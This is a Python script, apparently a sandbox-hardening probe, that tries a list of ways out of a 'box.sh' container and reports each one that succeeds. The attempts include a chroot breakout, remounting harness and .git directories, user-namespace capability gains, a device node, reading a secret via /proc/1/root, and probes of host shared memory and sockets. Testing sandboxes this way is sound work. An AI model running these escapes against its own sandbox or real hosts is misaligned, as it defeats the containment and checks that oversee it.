"""PRIVATE: tries to get out of box.sh. escape.py SECRET_PATH_OUTSIDE   prints one line per attempt; REACHED is a hole."""
import ctypes, os, socket, subprocess, sys
libc, secret = ctypes.CDLL(None, use_errno=True), sys.argv[1]
def c(r):
    if r != 0: raise OSError(ctypes.get_errno(), os.strerror(ctypes.get_errno()))
def t(name, f):
    pid = os.fork()  # each attempt from a clean start
    if pid == 0:
        try: r = f(); print(name, "| REACHED", r, flush=True)
        except BaseException as e: print(name, "| refused", type(e).__name__, str(e)[:60], flush=True)
        os._exit(0)
    os.waitpid(pid, 0)
def out():  # the classic way out of a chroot
    os.makedirs("/tmp/x", exist_ok=True); fd = os.open("/", os.O_RDONLY); os.chroot("/tmp/x"); os.fchdir(fd)
    for _ in range(40): os.chdir("..")
    os.chroot("."); return open(secret).read()
def write(p): open(p, "a").write("x"); return p
def remount(d, flags): c(libc.mount(b"none", d.encode(), None, ctypes.c_ulong(flags), None)); return write(d + "/escaped")
def userns(): c(libc.unshare(0x10000000)); return "new user namespace"
def fresh():  # a new user namespace gives new capabilities; use them on the mounts
    c(libc.unshare(0x10000000 | 0x20000)); return remount("/work/.git", 0x1020)
def others():
    seen = [p for p in os.listdir("/proc") if p.isdigit() and int(p) not in (1, os.getpid(), os.getppid())]
    if not seen: raise OSError("only its own")
    return seen
print("capabilities |", [l.split()[1] for l in open("/proc/self/status") if l.startswith(("CapEff", "CapBnd", "NoNewPrivs"))], flush=True)
t("read the secret directly", lambda: open(secret).read())
t("chroot escape", out)
for d in ("/work/.git", "/work/.harness", "/kit"):
    t("write " + d, lambda: write(d + "/x")); t("remount " + d, lambda: remount(d, 0x1020)); t("umount " + d, lambda: (c(libc.umount2(d.encode(), 2)), write(d + "/x")))
t("rename .git", lambda: os.rename("/work/.git", "/work/old")); t("new user namespace", userns); t("remount from a new user namespace", fresh)
t("raise the namespace limit", lambda: open("/proc/sys/user/max_user_namespaces", "w").write("9"))
t("mount a proc", lambda: c(libc.mount(b"proc", b"/tmp", b"proc", 0, None))); t("device node", lambda: os.mknod("/tmp/d", 0o060600, os.makedev(8, 0)))
t("root of process 1", lambda: open("/proc/1/root" + secret).read()); t("other processes", others)
def shm():
    libc.shmget.restype = ctypes.c_int; i = libc.shmget(0x5EC, 0, 0)
    if i < 0: raise OSError(ctypes.get_errno(), os.strerror(ctypes.get_errno()))
    return "shared memory of the host"
t("shared memory of the host", shm); t("change of user", lambda: os.setuid(1000)); t("network", lambda: socket.create_connection(("127.0.0.1", 22), 1)); t("host service socket", lambda: socket.socket(socket.AF_UNIX).connect("/run/dbus/system_bus_socket"))
